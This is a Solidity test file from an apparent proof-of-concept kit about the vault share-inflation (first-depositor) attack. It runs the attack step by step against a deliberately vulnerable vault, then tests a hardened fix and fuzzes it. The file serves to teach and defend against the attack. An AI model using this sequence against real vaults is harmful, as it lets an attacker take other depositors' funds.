// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {PoCBase} from "poc-kit/PoCBase.sol";
import {MockERC20} from "poc-kit/utils/MockERC20.sol";
import {NaiveVault} from "poc-kit/examples/vault-inflation/NaiveVault.sol";
import {HardenedVault} from "poc-kit/examples/vault-inflation/HardenedVault.sol";

contract VaultInflationTest is PoCBase {
    MockERC20 internal usdc;

    uint256 internal constant DONATION = 10_000e6;
    uint256 internal constant VICTIM_DEPOSIT = 10_000e6;

    function setUp() public {
        usdc = new MockERC20("USD Coin", "USDC", 6);
        usdc.mint(attacker, DONATION + 1);
        usdc.mint(victim, VICTIM_DEPOSIT);
    }

    /// @notice Classic first-depositor attack: the victim's deposit mints 0 shares
    ///         and the attacker redeems the whole vault.
    function test_exploit_firstDepositorStealsDeposit() public {
        NaiveVault vault = new NaiveVault(usdc);
        snapshot(address(usdc), attacker);
        snapshot(address(usdc), victim);

        // 1. Attacker mints a single share for 1 wei.
        vm.startPrank(attacker);
        usdc.approve(address(vault), type(uint256).max);
        vault.deposit(1);
        // 2. Attacker donates directly, so one share is now worth DONATION + 1.
        require(usdc.transfer(address(vault), DONATION), "donation failed");
        vm.stopPrank();

        // 3. Victim deposits; shares = 10_000e6 * 1 / (10_000e6 + 1) = 0.
        vm.startPrank(victim);
        usdc.approve(address(vault), type(uint256).max);
        uint256 victimShares = vault.deposit(VICTIM_DEPOSIT);
        vm.stopPrank();
        assertEq(victimShares, 0, "victim should receive zero shares");

        // 4. Attacker redeems the only share and takes everything.
        vm.prank(attacker);
        vault.redeem(1);

        logDelta("attacker", address(usdc), attacker);
        logDelta("victim", address(usdc), victim);
        assertGainAtLeast(address(usdc), attacker, VICTIM_DEPOSIT);
        assertLossAtLeast(address(usdc), victim, VICTIM_DEPOSIT);
    }

    /// @notice With internal accounting and virtual shares, the donation does
    ///         not move the share price and the victim keeps their deposit.
    function test_fix_donationDoesNotStealDeposit() public {
        HardenedVault vault = new HardenedVault(usdc);

        vm.startPrank(attacker);
        usdc.approve(address(vault), type(uint256).max);
        vault.deposit(1);
        require(usdc.transfer(address(vault), DONATION), "donation failed");
        vm.stopPrank();

        vm.startPrank(victim);
        usdc.approve(address(vault), type(uint256).max);
        uint256 victimShares = vault.deposit(VICTIM_DEPOSIT);
        assertGt(victimShares, 0, "victim must receive shares");
        uint256 redeemed = vault.redeem(victimShares);
        vm.stopPrank();

        // Rounding may cost the victim at most 1 wei.
        assertApproxEqAbs(redeemed, VICTIM_DEPOSIT, 1, "victim must get their deposit back");
    }

    /// @notice Fuzz: in the hardened vault a deposit followed by a redeem never
    ///         returns more than was deposited (no value is created from rounding).
    function testFuzz_fix_roundTripNeverProfits(uint256 seed, uint256 amount) public {
        HardenedVault vault = new HardenedVault(usdc);
        seed = bound(seed, 1, 1_000_000e6);
        amount = bound(amount, 1, 1_000_000e6);

        usdc.mint(alice, seed);
        usdc.mint(bob, amount);

        vm.startPrank(alice);
        usdc.approve(address(vault), seed);
        vault.deposit(seed);
        vm.stopPrank();

        vm.startPrank(bob);
        usdc.approve(address(vault), amount);
        uint256 shares;
        try vault.deposit(amount) returns (uint256 s) {
            shares = s;
        } catch {
            vm.stopPrank();
            return; // ZeroShares: nothing taken, nothing to check
        }
        uint256 out = vault.redeem(shares);
        vm.stopPrank();

        assertLe(out, amount, "round trip must not create value");
    }
}
